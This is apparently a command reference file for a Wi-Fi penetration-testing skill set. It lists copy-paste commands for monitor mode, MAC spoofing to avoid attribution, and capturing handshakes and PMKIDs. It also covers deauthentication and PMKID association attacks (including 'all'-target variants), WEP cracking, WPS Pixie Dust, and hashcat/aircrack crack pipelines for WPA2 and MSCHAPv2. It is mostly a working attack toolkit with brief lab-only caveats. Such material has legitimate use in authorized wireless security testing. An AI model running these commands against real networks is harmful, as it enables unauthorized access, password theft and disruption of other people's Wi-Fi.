# Wi-Fi Command Arsenal — `godmode-wifi` (umbrella)

Exhaustive, copy-paste command set for the whole 802.11 engagement lifecycle — adapter bring-up, monitor mode, survey, capture, and the crack pipelines per security mode. Authorized/owned-lab targets only; attack only sanctioned SSIDs; never deauth third parties. `SKILL.md` holds the curated subset and the decision tree — this file is the long tail. Flag names for `hcxdumptool` and some drivers change between releases: always confirm with `--help` / `man`.

Legend: `wlan0` = managed iface, `wlan0mon` = monitor iface, `<BSSID>` = AP MAC, `<CH>` = channel, `<CLIENT>` = station MAC.

---

## 1. Adapter, driver & regulatory bring-up

```bash
# identify hardware + driver
iw dev; iw list | grep -A10 "Supported interface modes"   # look for "monitor"
sudo airmon-ng                                            # PHY / iface / driver / chipset
lsusb; dmesg | grep -i -E "mt76|ath9k|rtl88|8812|8814"    # which driver bound

# regulatory domain FIRST — wrong domain hides channels and caps/blocks TX power
sudo iw reg set US            # country of the TEST LOCATION; BO/GY/etc. unlock extra channels but are often illegal
iw reg get

# 6 GHz / Wi-Fi 6E needs modern silicon (MT7921AU/MT7925); 2.4/5-only cards miss 6 GHz
iw phy | grep -A2 "6000 MHz\|5955\|5975"                  # does the PHY even expose 6 GHz?
```

Chipset quick-reference (verify against aircrack-ng compatibility list):

| Chipset | Bands | Driver | Notes |
|---|---|---|---|
| Atheros AR9271 | 2.4 | `ath9k_htc` (mainline) | rock-solid injection, 2.4 only |
| MediaTek MT7612U | 2.4/5 | `mt76` (mainline) | excellent monitor/inject, DFS |
| MediaTek MT7921AU/MT7925 | 2.4/5/**6** | `mt7921u`/`mt7925u` | needed to SEE 6 GHz; driver maturity varies |
| Realtek RTL8812AU | 2.4/5 | out-of-tree `8812au` DKMS | breaks on kernel updates; good inject |
| Realtek RTL8814AU | 2.4/5 | out-of-tree | high power, fragile driver |

## 2. Monitor mode (airmon-ng and manual)

```bash
# airmon-ng path
sudo airmon-ng check kill                 # stop NetworkManager/wpa_supplicant
sudo airmon-ng start wlan0                # -> wlan0mon
sudo airmon-ng start wlan0 6              # start locked on channel 6

# manual path (no airmon-ng)
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
sudo iw dev wlan0mon set channel 6 HT40+  # explicit channel/width

# MAC hygiene (attribution)
sudo ip link set wlan0 down && sudo macchanger -r wlan0 && sudo ip link set wlan0 up

# verify injection — do NOT trust a card until this passes
sudo aireplay-ng --test wlan0mon

# restore
sudo airmon-ng stop wlan0mon && sudo systemctl start NetworkManager
```

## 3. Survey & classify (aircrack-ng suite)

```bash
# all-band discovery (a=5GHz, bg=2.4GHz); add 6GHz band letter if driver supports it
sudo airodump-ng --band abg wlan0mon

# log to all formats for offline analysis
sudo airodump-ng --band abg -w survey --output-format pcap,csv,kismet,netxml wlan0mon

# show WPS + vendor OUI inline (feeds godmode-wps and rogue-AP detection)
sudo airodump-ng --band abg --wps --manufacturer wlan0mon

# lock a target (channel + BSSID) to reliably catch handshakes/PMKIDs
sudo airodump-ng -c <CH> --bssid <BSSID> -w target wlan0mon
```

Reading `ENC/CIPHER/AUTH` → route: `WPA2 CCMP PSK` → `godmode-wpa2-psk`; `WPA3 CCMP SAE` → `godmode-wpa3-sae`; `WPA2/3 CCMP MGT` (802.1X) → `godmode-wpa-enterprise`; WPS present → `godmode-wps`; `OPN`/OWE → `godmode-evil-twin`.

## 4. hcxdumptool / hcxtools (modern capture + conversion)

```bash
# NOTE: hcxdumptool >= 6.3 sets the channel/band itself; do NOT pre-set with airmon.
#   Flags changed across versions: --enable_status -> --rds, --disable_client_attacks -> --attemptclientmax.
#   Always confirm with: hcxdumptool --help

# channel assignment scan (what's on which channel) before targeting
sudo hcxdumptool -i wlan0mon --do_rcascan

# capture PMKID + handshakes to pcapng, split-screen status
sudo hcxdumptool -i wlan0mon -w dump.pcapng --rds=1

# RESTRICT to in-scope BSSIDs (scope discipline) — filter list + filtermode
sudo hcxdumptool -i wlan0mon -w dump.pcapng --filterlist_ap=scope.txt --filtermode=2
# scope.txt = one BSSID per line (up to 256). filtermode=2 = attack ONLY listed APs.

# BPF filter alternative
sudo hcxdumptool -i wlan0mon -w dump.pcapng --bpfc=filter.bpf

# GPS wardriving
sudo hcxdumptool -i wlan0mon -w dump.pcapng --gpsd --nmea=track.nmea

# convert to hashcat 22000 (PMKID line type 01 + EAPOL type 02)
hcxpcapngtool -o hash.hc22000 dump.pcapng
# filter the hashes to a single target ESSID/BSSID
hcxhashtool -i hash.hc22000 --essid "TargetNet" -o target.hc22000
hcxhashtool -i hash.hc22000 --mac-ap <BSSID> -o target.hc22000
```

## 5. bettercap (interactive, scriptable)

```bash
sudo bettercap -iface wlan0
# inside the bettercap shell:
#   wifi.recon on                         # start 802.11 discovery + handshake/PMKID capture
#   set wifi.band 5                        # 2.4 (default) / 5 / dual
#   set wifi.recon.channel 1,6,11          # restrict hopping
#   wifi.recon <BSSID>                     # lock to one AP; wifi.recon clear to release
#   set wifi.handshakes.file /tmp/hs.pcap  # where captures go
#   set wifi.handshakes.aggregate false    # one file per AP
#   wifi.assoc <BSSID>                     # PMKID association attack (or: wifi.assoc all)
#   wifi.deauth <BSSID>                    # deauth (SCOPE ONLY; or wifi.deauth all - avoid)
#   wifi.show                              # table of discovered APs/clients
# headless / caplet:
sudo bettercap -iface wlan0 -eval "wifi.recon on; set wifi.handshakes.file hs.pcap; wifi.assoc all"
```

## 6. wifite2 (one-shot automation)

```bash
sudo wifite -i wlan0mon --kill                 # auto monitor mode + kill interferers
sudo wifite --wpa --dict rockyou.txt           # only WPA/WPA2, crack with this dict
sudo wifite --pmkid                            # client-less PMKID only
sudo wifite --wps --wps-only                   # WPS (reaver/bully/pixiewps) only
sudo wifite -5                                 # include 5 GHz
sudo wifite -b <BSSID> --skip-crack            # capture only, crack offline later
sudo wifite --crack --dict rockyou.txt         # crack previously captured handshakes
```

## 7. WEP (legacy — instant break, recommend decommission)

```bash
sudo airodump-ng -c <CH> --bssid <BSSID> -w wep wlan0mon   # collect IVs
sudo aireplay-ng --arpreplay -b <BSSID> -h <YOUR_MAC> wlan0mon  # accelerate IV collection
aircrack-ng -K wep-01.cap            # KoreK; default is PTW (fewer IVs needed)
```

## 8. Crack pipelines per mode (hand-off summary)

```bash
# WPA/WPA2-PSK  (godmode-wpa2-psk)
hcxpcapngtool -o hash.hc22000 capture.pcapng
hashcat -m 22000 hash.hc22000 rockyou.txt -r rules/best64.rule
aircrack-ng -w rockyou.txt -b <BSSID> capture-01.cap          # CPU fallback

# WPA3-SAE      (godmode-wpa3-sae) — NOT offline-crackable; downgrade to WPA2 handshake first

# WPA-Enterprise MSCHAPv2  (godmode-wpa-enterprise)
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best64.rule  # NetNTLMv1/MSCHAPv2
asleap -C <challenge> -R <response> -W rockyou.txt

# WPS PIN -> PSK (godmode-wps)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv          # Pixie Dust first
```

## 9. GPU tuning (hashcat, mode 22000/5500)

```bash
hashcat -b -m 22000                     # benchmark the rig
hashcat -m 22000 hash.hc22000 wl.txt -w 3 --status --status-timer=10
hashcat -m 22000 hash.hc22000 wl.txt -O   # optimized kernels (CAPS candidate length ~27/31!)
hashcat -m 22000 hash.hc22000 --show      # recovered keys
```
